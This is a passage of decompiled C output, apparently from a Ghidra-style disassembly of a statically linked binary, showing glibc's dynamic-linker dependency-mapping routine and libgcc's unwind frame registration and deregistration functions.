                uVar13 = (ulong)uVar27;
                uVar27 = uVar27 + 1;
                local_4b0[uVar13] = local_458;
              }
              plVar25 = plVar19;
              if (*(byte *)(local_458 + 0x354) < 0x40) {
                local_4c0 = (uint *)CONCAT44(local_4c0._4_4_,(int)local_4c0 + 1);
                local_4d0[2] = (long)plVar19;
                *(byte *)(local_458 + 0x354) = *(byte *)(local_458 + 0x354) & 0x3f | 0x40;
                lVar21 = *(long *)(local_458 + 0x20);
                plVar25 = local_4a8;
              }
              else {
                do {
                  plVar15 = plVar25;
                  plVar25 = (long *)plVar15[2];
                  if (plVar25 == (long *)0x0) {
                    lVar21 = plVar19[1];
                    *local_4d0 = *plVar19;
                    local_4d0[1] = lVar21;
                    local_4d0[2] = plVar19[2];
                    puVar23 = puVar24 + -0x20;
                    goto LAB_00473fa4;
                  }
                } while (plVar25[1] != local_458);
                local_4d0[2] = (long)plVar19;
                if ((long *)plVar15[2] == local_4a8) {
                  local_4a8 = plVar15;
                }
                plVar15[2] = ((long *)plVar15[2])[2];
                lVar21 = *(long *)(local_458 + 0x20);
                plVar25 = local_4a8;
              }
              if (lVar21 != 0) {
                *(undefined8 *)(lVar21 + 0x18) = *(undefined8 *)(local_458 + 0x18);
              }
              if (*(long *)(local_458 + 0x18) != 0) {
                *(long *)(*(long *)(local_458 + 0x18) + 0x20) = lVar21;
              }
              lVar21 = plVar19[1];
              *(undefined8 *)(local_458 + 0x20) = *(undefined8 *)(lVar21 + 0x20);
              *(long *)(lVar21 + 0x20) = local_458;
              if (*(long *)(local_458 + 0x20) != 0) {
                *(long *)(*(long *)(local_458 + 0x20) + 0x18) = local_458;
              }
              *(long *)(local_458 + 0x18) = lVar21;
              bVar31 = plVar25 != local_4d0;
              local_4d0 = plVar19;
              local_4a8 = plVar19;
              if (bVar31) {
                puVar23 = puVar24 + -0x20;
                local_4a8 = plVar25;
              }
            }
LAB_00473fa4:
            uVar13 = puVar28[2];
            puVar28 = puVar28 + 2;
            puVar22 = puVar23;
            puVar24 = puVar23;
            plVar25 = local_4b0;
            plVar19 = local_4f8[0];
            if (uVar13 == 0) goto LAB_00473d51;
          }
          pcVar30 = (char *)((long)local_4a0 + puVar28[1]);
          *(undefined8 *)(puVar22 + -8) = 0x473fce;
          lVar21 = _dl_dst_count(pcVar30);
          pcVar9 = pcVar30;
          if (lVar21 == 0) {
LAB_00473f03:
            local_460 = pcVar9;
            *(undefined8 *)(puVar24 + -8) = 0x473f24;
            iVar7 = _dl_catch_exception(local_498,openaux,&local_478);
            if (local_490 == 0) {
              puVar22 = puVar24;
              if (*(byte *)(local_458 + 0x354) < 0x40) {
                puVar22 = puVar24 + -0x20;
                local_4c0 = (uint *)CONCAT44(local_4c0._4_4_,(int)local_4c0 + 1);
                plVar19 = (long *)((ulong)(puVar24 + -0x11) & 0xfffffffffffffff0);
                plVar19[1] = local_458;
                *(int *)plVar19 = 0;
                plVar19[2] = 0;
                local_4a8[2] = (long)plVar19;
                *(byte *)(local_458 + 0x354) = *(byte *)(local_458 + 0x354) & 0x3f | 0x40;
                local_4a8 = plVar19;
              }
              puVar23 = puVar22;
              if (local_4b0 != (long *)0x0) {
                uVar13 = (ulong)uVar27;
                uVar27 = uVar27 + 1;
                local_4b0[uVar13] = local_458;
              }
              goto LAB_00473fa4;
            }
LAB_00474168:
            uVar26 = SUB84(local_4c8,0);
            puVar22 = puVar24;
            if (iVar7 == 0) {
              iVar7 = -1;
            }
            goto LAB_00474196;
          }
          if (__libc_enable_secure != 0) {
LAB_00474aac:
            *(undefined8 *)(puVar22 + -8) = 0x474abf;
            _dl_signal_error(0,pcVar30,0,"DST not allowed in SUID/SGID programs");
          }
          *(undefined8 *)(puVar22 + -8) = 0x473e88;
          sVar8 = strlen(pcVar30);
          pcVar9 = (char *)plVar10[0x71];
          if (pcVar9 == (char *)0x0) {
            if (*(char *)plVar10[1] != '\0') {
              *(undefined8 *)(puVar22 + -8) = 0x474ade;
              __libc_assert_fail("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-deps.c",
                                 0xe4,"_dl_map_object_deps");
            }
            local_4b8 = sVar8;
            *(undefined8 *)(puVar22 + -8) = 0x474001;
            pcVar9 = (char *)_dl_get_origin();
            plVar10[0x71] = (long)pcVar9;
            sVar8 = local_4b8;
            if ((char *)0xfffffffffffffffd < pcVar9 + -1) goto LAB_00474020;
LAB_00473ea5:
            local_4b8 = sVar8;
            *(undefined8 *)(puVar22 + -8) = 0x473eb1;
            uVar13 = strlen(pcVar9);
            sVar8 = local_4b8;
          }
          else {
            if (pcVar9 != (char *)0xffffffffffffffff) goto LAB_00473ea5;
LAB_00474020:
            uVar13 = 0;
          }
          uVar18 = _dl_platformlen;
          if (_dl_platformlen < 0x14) {
            uVar18 = 0x14;
          }
          if (uVar18 < uVar13) {
            uVar18 = uVar13;
          }
          lVar21 = -(sVar8 + 0x17 + (uVar18 - 4) * lVar21 & 0xfffffffffffffff0);
          *(undefined8 *)(puVar22 + lVar21 + -8) = 0x473efa;
          pcVar9 = (char *)_dl_dst_substitute(plVar10,pcVar30,
                                              (ulong)(puVar22 + lVar21 + 0xf) & 0xfffffffffffffff0);
          puVar24 = puVar22 + lVar21;
          if (*pcVar9 != '\0') goto LAB_00473f03;
LAB_00474120:
          puVar24 = puVar22 + lVar21;
          puVar23 = puVar22 + lVar21;
          if (((byte)_dl_debug_mask & 1) == 0) goto LAB_00473fa4;
          puVar28 = puVar28 + 2;
          *(undefined8 *)(puVar22 + lVar21 + -8) = 0x474142;
          _dl_debug_printf("cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                           ,pcVar30);
          uVar13 = *puVar28;
          puVar22 = puVar22 + lVar21;
          plVar25 = local_4b0;
          plVar19 = local_4f8[0];
        } while (uVar13 != 0);
      }
    }
LAB_00473d51:
    if (plVar25 != (long *)0x0) {
      plVar25[uVar27] = 0;
      local_4b0 = plVar19;
      local_4a0 = plVar25;
      *(undefined8 *)(puVar24 + -8) = 0x473d86;
      __src = (undefined8 *)malloc((ulong)(uVar27 * 2 + 3) << 3);
      plVar25 = local_448;
      plVar19 = local_4a0;
      if (__src == (undefined8 *)0x0) {
        plVar19 = local_4d8;
        if (local_448 != local_4e8) {
          local_4a0 = local_4d8;
          *(undefined8 *)(puVar24 + -8) = 0x474b67;
          free(plVar25);
          plVar19 = local_4a0;
        }
        lVar21 = plVar19[1];
        *(undefined8 *)(puVar24 + -8) = 0x474b85;
        _dl_signal_error(0xc,lVar21,0,"cannot allocate dependency list");
      }
      *__src = plVar10;
      sVar8 = (ulong)(uVar27 + 1) * 8;
      local_4a0 = local_4b0;
      *(undefined8 *)(puVar24 + -8) = 0x473dc0;
      memcpy(__src + 1,plVar19,sVar8);
      *(undefined8 *)(puVar24 + -8) = 0x473dd5;
      memcpy(__src + (uVar27 + 2),__src,sVar8);
      plVar10[0x80] = (long)__src;
      *(byte *)((long)plVar10 + 0x356) = *(byte *)((long)plVar10 + 0x356) | 0x10;
      plVar19 = local_4a0;
    }
    if ((int)*plVar19 != 0) break;
LAB_00473df7:
    plVar10 = (long *)plVar19[1];
  } while( true );
  while (plVar19 = (long *)plVar19[2], plVar19 != (long *)0x0) {
    if ((int)*plVar19 == 0) goto LAB_00473df7;
  }
  iVar7 = 0;
  uVar26 = SUB84(local_4c8,0);
  puVar22 = puVar24;
LAB_00474196:
  plVar10 = local_448;
  iVar5 = local_4e0;
  plVar19 = local_4f8[1];
  plVar25 = local_4d8;
  if (local_448 != local_4e8) {
    local_4b0 = (long *)CONCAT44(local_4b0._4_4_,uVar26);
    local_4a0 = (long *)CONCAT44(local_4a0._4_4_,iVar7);
    local_4a8 = local_4d8;
    *(undefined8 *)(puVar22 + -8) = 0x4741bc;
    free(plVar10);
    uVar26 = SUB84(local_4b0,0);
    plVar25 = local_4a8;
    iVar7 = (uint)local_4a0;
  }
  if ((*(int *)(in_FS_OFFSET + -0x10) == 0) && (iVar5 != 0)) {
    *(int *)(in_FS_OFFSET + -0x10) = iVar5;
  }
  local_4b8 = plVar25[0x80];
  if (local_4b8 != 0) {
    if ((*(byte *)((long)plVar25 + 0x354) & 3) == 2) {
      if (plVar25[0x5f] != 0) {
        *(undefined8 *)(puVar22 + -8) = 0x4748bd;
        __libc_assert_fail("map->l_searchlist.r_list == NULL","dl-deps.c",0x1c8,
                           "_dl_map_object_deps");
      }
    }
    else {
      local_4b8 = 0;
    }
  }
  local_4b0 = (long *)CONCAT44(local_4b0._4_4_,uVar26);
  iVar5 = (int)local_4c0 * 2;
  local_4a0 = (long *)CONCAT44(local_4a0._4_4_,iVar7);
  local_4a8 = plVar25;
  *(undefined8 *)(puVar22 + -8) = 0x474241;
  plVar10 = (long *)malloc((ulong)(iVar5 + 1) << 3);
  if (plVar10 == (long *)0x0) {
    lVar21 = local_4a8[1];
    *(undefined8 *)(puVar22 + -8) = 0x474af5;
    _dl_signal_error(0xc,lVar21,0,"cannot allocate symbol search list");
  }
  *(int *)(local_4a8 + 0x60) = (int)local_4c0;
  plVar25 = plVar10 + ((int)local_4c0 + 1);
  uVar13 = 0xffffffff;
  local_4a8[0x5f] = (long)plVar25;
  uVar18 = 0;
  do {
    plVar15 = (long *)plVar19[1];
    if ((int)local_4b0 != 0) {
      while( true ) {
        if ((*(byte *)((long)plVar15 + 0x355) & 0x40) == 0) goto LAB_004742d0;
        *(int *)(local_4a8 + 0x60) = (int)local_4a8[0x60] + -1;
        *(byte *)((long)plVar15 + 0x354) = *(byte *)((long)plVar15 + 0x354) & 0x3f;
        plVar19 = (long *)plVar19[2];
        if (plVar19 == (long *)0x0) break;
        plVar15 = (long *)plVar19[1];
      }
      break;
    }
LAB_004742d0:
    plVar25[uVar18] = (long)plVar15;
    uVar14 = (ulong)((int)uVar18 + 1);
    if (local_4a8 == plVar15) {
      uVar13 = uVar18;
    }
    *(byte *)((long)plVar15 + 0x354) = *(byte *)((long)plVar15 + 0x354) & 0x3f;
    plVar19 = (long *)plVar19[2];
    uVar18 = uVar14;
  } while (plVar19 != (long *)0x0);
  puVar4 = (uint *)local_4a8[0x81];
  plVar19 = local_4a8;
  if (puVar4 == (uint *)0x0) {
    puVar11 = (uint *)0x0;
    uVar26 = (uint)local_4a0;
  }
  else {
    if ((int)uVar18 == 0) {
      *(byte *)((long)local_4a8 + 0x354) = *(byte *)((long)local_4a8 + 0x354) & 0x3f;
      if (*puVar4 == 0) goto LAB_004749c7;
LAB_00474356:
      __src_00 = puVar4 + 2;
      local_4c0 = puVar4 + 6;
      local_4d0 = (long *)CONCAT44(local_4d0._4_4_,(int)uVar18);
      puVar11 = (uint *)0x0;
      uVar27 = 0;
      local_4d8 = (long *)CONCAT44(local_4d8._4_4_,(uint)local_4a0);
      local_4dc = (uint)uVar13;
      local_4b0 = local_4a8;
      local_4e8 = plVar10;
      local_4c8 = plVar25;
      do {
        while( true ) {
          uVar13 = (ulong)uVar27;
          if (*(byte *)(*(long *)(__src_00 + uVar13 * 2) + 0x354) < 0x40) break;
          uVar29 = *(uint *)(local_4b0 + 0x82);
          local_4a8 = (long *)(uVar13 * 8);
          *(undefined8 *)(puVar22 + -8) = 0x4743e5;
          puVar11 = (uint *)malloc((ulong)uVar29 * 8 + 8);
          plVar19 = local_4a8;
          if (puVar11 == (uint *)0x0) break;
          local_4a0 = (long *)CONCAT44(local_4a0._4_4_,uVar27 + 1);
          *(undefined8 *)(puVar22 + -8) = 0x47440b;
          memcpy(puVar11 + 2,__src_00,(size_t)plVar19);
          uVar29 = *puVar4;
          uVar16 = (uint)local_4a0;
          if ((uint)local_4a0 < uVar29) {
            puVar12 = __src_00 + ((ulong)local_4a0 & 0xffffffff) * 2;
            uVar18 = (ulong)uVar27;
            do {
              uVar14 = uVar18;
              if (*(byte *)(*(long *)puVar12 + 0x354) < 0x40) {
                uVar14 = (ulong)((int)uVar18 + 1);
                *(long *)(puVar11 + uVar18 * 2 + 2) = *(long *)puVar12;
              }
              puVar12 = puVar12 + 2;
              uVar18 = uVar14;
            } while (local_4c0 + (((uVar29 - 2) - uVar27) + uVar13) * 2 != puVar12);
            uVar16 = ((uVar29 - 1) + (uint)local_4a0) - uVar27;
            uVar27 = (uint)uVar14;
          }
          *puVar11 = uVar27;
          uVar27 = uVar16 + 1;
          if (*puVar4 <= uVar27) goto LAB_00474478;
        }
        uVar27 = uVar27 + 1;
      } while (uVar27 < *puVar4);
LAB_00474478:
      uVar18 = (ulong)local_4d0 & 0xffffffff;
      uVar13 = (ulong)local_4dc;
      plVar19 = local_4b0;
      plVar25 = local_4c8;
      plVar10 = local_4e8;
      plVar15 = local_4d8;
      if ((int)local_4d0 == 0) goto LAB_004749c7;
    }
    else {
      plVar15 = plVar25;
      do {
        lVar21 = *plVar15;
        plVar15 = plVar15 + 1;
        *(byte *)(lVar21 + 0x354) = *(byte *)(lVar21 + 0x354) & 0x3f | 0x40;
      } while (plVar25 + uVar18 != plVar15);
      *(byte *)((long)local_4a8 + 0x354) = *(byte *)((long)local_4a8 + 0x354) & 0x3f;
      if (*puVar4 != 0) goto LAB_00474356;
      puVar11 = (uint *)0x0;
      plVar15 = local_4a0;
    }
    plVar20 = plVar25;
    do {
      lVar21 = *plVar20;
      plVar20 = plVar20 + 1;
      *(byte *)(lVar21 + 0x354) = *(byte *)(lVar21 + 0x354) & 0x3f;
      uVar26 = (int)plVar15;
    } while (plVar25 + uVar18 != plVar20);
  }
  uVar27 = (uint)uVar13;
  uVar29 = (uint)uVar18;
  if (uVar27 < uVar29) {
    local_4a8 = plVar19;
    if (uVar27 == 0) {
      local_4a0 = (long *)CONCAT44(local_4a0._4_4_,uVar26);
      *(undefined8 *)(puVar22 + -8) = 0x474869;
      memcpy(plVar10,plVar25,uVar18 * 8);
      uVar26 = SUB84(local_4a0,0);
    }
    else {
      *plVar10 = plVar25[uVar13];
      lVar21 = 0;
      do {
        *(undefined8 *)((long)plVar10 + lVar21 + 8) = *(undefined8 *)((long)plVar25 + lVar21);
        lVar21 = lVar21 + 8;
      } while (uVar13 * 8 - lVar21 != 0);
      uVar16 = uVar27 + 1;
      if (uVar16 < uVar29) {
        lVar21 = (ulong)uVar16 * 8;
        do {
          *(undefined8 *)((long)plVar10 + lVar21) = *(undefined8 *)((long)plVar25 + lVar21);
          lVar21 = lVar21 + 8;
        } while (lVar21 != ((ulong)uVar16 + 1 + (ulong)((uVar29 - 2) - uVar27)) * 8);
      }
    }
    lVar21 = *plVar10;
    local_4a0 = (long *)CONCAT44(local_4a0._4_4_,uVar26);
    lVar3 = *(long *)(&DAT_004adca0 + *(long *)(lVar21 + 0x30) * 0xa0);
    *(undefined8 *)(puVar22 + -8) = 0x4745ad;
    _dl_sort_maps(plVar10,uVar18,lVar3 != lVar21,0);
    plVar10[uVar18] = 0;
    *(byte *)((long)local_4a8 + 0x356) = *(byte *)((long)local_4a8 + 0x356) | 0x10;
    local_4a8[0x80] = (long)plVar10;
    if (puVar11 != (uint *)0x0) {
      lVar21 = local_4a8[0x81];
      local_4a8[0x81] = (long)puVar11;
      *(undefined8 *)(puVar22 + -8) = 0x4745ea;
      _dl_scope_free(lVar21);
    }
    if (local_4b8 != 0) {
      *(undefined8 *)(puVar22 + -8) = 0x474609;
      _dl_scope_free();
    }
    uVar13 = (ulong)local_4a0 & 0xffffffff;
    if ((int)local_4a0 == 0) {
      return;
    }
    if ((int)local_4a0 == -1) {
      uVar13 = 0;
    }
    *(undefined8 *)(puVar22 + -8) = 0x474b0f;
    _dl_signal_exception(uVar13,local_498,0);
LAB_00474b0f:
    *(undefined8 *)(puVar22 + -8) = 0x474b2e;
    __libc_assert_fail("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-deps.c",0x10f,
                       "_dl_map_object_deps");
  }
LAB_004749c7:
  *(undefined8 *)(puVar22 + -8) = 0x4749e6;
  __libc_assert_fail("map_index < nlist","dl-deps.c",0x214,"_dl_map_object_deps");
}

// ---- btree_handle_root_split.part.0 @ 0047a3e0 ----

void btree_handle_root_split_part_0(undefined8 param_1,long *param_2,long *param_3)

{
  undefined4 uVar1;
  long lVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  long lVar5;
  
  lVar5 = btree_allocate_node(param_1,*(int *)(*param_2 + 0xc) == 0);
  lVar2 = *param_2;
  uVar3 = *(undefined8 *)(lVar2 + 0x18);
  uVar1 = *(undefined4 *)(lVar2 + 8);
  *(undefined8 *)(lVar5 + 0x10) = *(undefined8 *)(lVar2 + 0x10);
  *(undefined8 *)(lVar5 + 0x18) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0x20);
  uVar4 = *(undefined8 *)(lVar2 + 0x28);
  *(undefined4 *)(lVar5 + 8) = uVar1;
  *(undefined8 *)(lVar5 + 0x20) = uVar3;
  *(undefined8 *)(lVar5 + 0x28) = uVar4;
  uVar3 = *(undefined8 *)(lVar2 + 0x38);
  *(undefined8 *)(lVar5 + 0x30) = *(undefined8 *)(lVar2 + 0x30);
  *(undefined8 *)(lVar5 + 0x38) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0x48);
  *(undefined8 *)(lVar5 + 0x40) = *(undefined8 *)(lVar2 + 0x40);
  *(undefined8 *)(lVar5 + 0x48) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0x58);
  *(undefined8 *)(lVar5 + 0x50) = *(undefined8 *)(lVar2 + 0x50);
  *(undefined8 *)(lVar5 + 0x58) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0x68);
  *(undefined8 *)(lVar5 + 0x60) = *(undefined8 *)(lVar2 + 0x60);
  *(undefined8 *)(lVar5 + 0x68) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0x78);
  *(undefined8 *)(lVar5 + 0x70) = *(undefined8 *)(lVar2 + 0x70);
  *(undefined8 *)(lVar5 + 0x78) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0x88);
  *(undefined8 *)(lVar5 + 0x80) = *(undefined8 *)(lVar2 + 0x80);
  *(undefined8 *)(lVar5 + 0x88) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0x98);
  *(undefined8 *)(lVar5 + 0x90) = *(undefined8 *)(lVar2 + 0x90);
  *(undefined8 *)(lVar5 + 0x98) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0xa8);
  *(undefined8 *)(lVar5 + 0xa0) = *(undefined8 *)(lVar2 + 0xa0);
  *(undefined8 *)(lVar5 + 0xa8) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0xb8);
  *(undefined8 *)(lVar5 + 0xb0) = *(undefined8 *)(lVar2 + 0xb0);
  *(undefined8 *)(lVar5 + 0xb8) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 200);
  *(undefined8 *)(lVar5 + 0xc0) = *(undefined8 *)(lVar2 + 0xc0);
  *(undefined8 *)(lVar5 + 200) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0xd8);
  *(undefined8 *)(lVar5 + 0xd0) = *(undefined8 *)(lVar2 + 0xd0);
  *(undefined8 *)(lVar5 + 0xd8) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0xe8);
  *(undefined8 *)(lVar5 + 0xe0) = *(undefined8 *)(lVar2 + 0xe0);
  *(undefined8 *)(lVar5 + 0xe8) = uVar3;
  uVar3 = *(undefined8 *)(lVar2 + 0xf8);
  *(undefined8 *)(lVar5 + 0xf0) = *(undefined8 *)(lVar2 + 0xf0);
  *(undefined8 *)(lVar5 + 0xf8) = uVar3;
  *(undefined8 *)(lVar2 + 0x10) = 0xffffffffffffffff;
  *(long *)(lVar2 + 0x18) = lVar5;
  *(undefined8 *)(lVar2 + 8) = 1;
  *param_3 = lVar2;
  *param_2 = lVar5;
  return;
}

// ---- __deregister_frame_info_bases.part.0 @ 0047b8b0 ----

long __deregister_frame_info_bases_part_0(undefined8 param_1)

{
  byte bVar1;
  long lVar2;
  long local_18;
  long local_10;
  
  lVar2 = btree_remove(registered_objects,param_1);
  if (lVar2 == 0) {
    if (in_shutdown == '\0') {
      abort();
    }
  }
  else {
    get_pc_range(lVar2,&local_18);
    if (local_18 == local_10) {
      bVar1 = *(byte *)(lVar2 + 0x20);
    }
    else {
      btree_remove(&registered_frames);
      bVar1 = *(byte *)(lVar2 + 0x20);
    }
    if ((bVar1 & 1) != 0) {
      free(*(void **)(lVar2 + 0x18));
      return lVar2;
    }
  }
  return lVar2;
}

// ---- __register_frame_info_bases @ 0047c100 ----

void __register_frame_info_bases
               (int *param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4)

{
  long local_18;
  long local_10;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    param_2[1] = param_3;
    param_2[2] = param_4;
    param_2[3] = param_1;
    *param_2 = 0xffffffffffffffff;
    param_2[4] = 0x7f8;
    btree_insert_isra_0(registered_objects,param_1,1,param_2);
    get_pc_range(param_2,&local_18);
    btree_insert_isra_0(&registered_frames,local_18,local_10 - local_18,param_2);
    return;
  }
  return;
}

// ---- __register_frame_info @ 0047c180 ----
void __register_frame_info(int *param_1,undefined8 *param_2)

{
  undefined8 uVar1;
  undefined8 uVar2;
  long local_18;
  long local_10;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    param_2[3] = param_1;
    uVar2 = _UNK_004860d8;
    uVar1 = _DAT_004860d0;
    param_2[2] = 0;
    param_2[4] = 0x7f8;
    *param_2 = uVar1;
    param_2[1] = uVar2;
    btree_insert_isra_0(registered_objects,param_1,1,param_2);
    get_pc_range(param_2,&local_18);
    btree_insert_isra_0(&registered_frames,local_18,local_10 - local_18,param_2);
    return;
  }
  return;
}

// ---- __register_frame @ 0047c200 ----
void __register_frame(int *param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  long local_28;
  long local_20;
  
  if (*param_1 == 0) {
    return;
  }
  puVar3 = (undefined8 *)malloc(0x30);
  uVar2 = _UNK_004860d8;
  uVar1 = _DAT_004860d0;
  puVar3[3] = param_1;
  puVar3[2] = 0;
  puVar3[4] = 0x7f8;
  *puVar3 = uVar1;
  puVar3[1] = uVar2;
  btree_insert_isra_0(registered_objects,param_1,1,puVar3);
  get_pc_range(puVar3,&local_28);
  btree_insert_isra_0(&registered_frames,local_28,local_20 - local_28,puVar3);
  return;
}

// ---- __register_frame_info_table_bases @ 0047c290 ----

void __register_frame_info_table_bases
               (undefined8 param_1,undefined8 *param_2,undefined8 param_3,undefined8 param_4)

{
  long local_18;
  long local_10;
  
  param_2[1] = param_3;
  param_2[2] = param_4;
  param_2[3] = param_1;
  *param_2 = 0xffffffffffffffff;
  param_2[4] = 0x7fa;
  btree_insert_isra_0(registered_objects,param_1,1,param_2);
  get_pc_range(param_2,&local_18);
  btree_insert_isra_0(&registered_frames,local_18,local_10 - local_18,param_2);
  return;
}

// ---- __register_frame_info_table @ 0047c300 ----
void __register_frame_info_table(undefined8 param_1,undefined8 *param_2)

{
  undefined8 uVar1;
  undefined8 uVar2;
  long local_18;
  long local_10;
  
  param_2[3] = param_1;
  uVar2 = _UNK_004860d8;
  uVar1 = _DAT_004860d0;
  param_2[2] = 0;
  param_2[4] = 0x7fa;
  *param_2 = uVar1;
  param_2[1] = uVar2;
  btree_insert_isra_0(registered_objects,param_1,1,param_2);
  get_pc_range(param_2,&local_18);
  btree_insert_isra_0(&registered_frames,local_18,local_10 - local_18,param_2);
  return;
}

// ---- __register_frame_table @ 0047c370 ----
void __register_frame_table(undefined8 param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  long local_28;
  long local_20;
  
  puVar3 = (undefined8 *)malloc(0x30);
  uVar2 = _UNK_004860d8;
  uVar1 = _DAT_004860d0;
  puVar3[3] = param_1;
  puVar3[2] = 0;
  puVar3[4] = 0x7fa;
  *puVar3 = uVar1;
  puVar3[1] = uVar2;
  btree_insert_isra_0(registered_objects,param_1,1,puVar3);
  get_pc_range(puVar3,&local_28);
  btree_insert_isra_0(&registered_frames,local_28,local_20 - local_28,puVar3);
  return;
}

// ---- __deregister_frame_info_bases @ 0047c3f0 ----

undefined8 __deregister_frame_info_bases(int *param_1)

{
  undefined8 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame_info @ 0047c410 ----

undefined8 __deregister_frame_info(int *param_1)

{
  undefined8 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame @ 0047c430 ----

void __deregister_frame(int *param_1)

{
  void *__ptr;
  
  if (*param_1 == 0) {
    return;
  }
  __ptr = (void *)__deregister_frame_info_bases_part_0();
  free(__ptr);
  return;
}
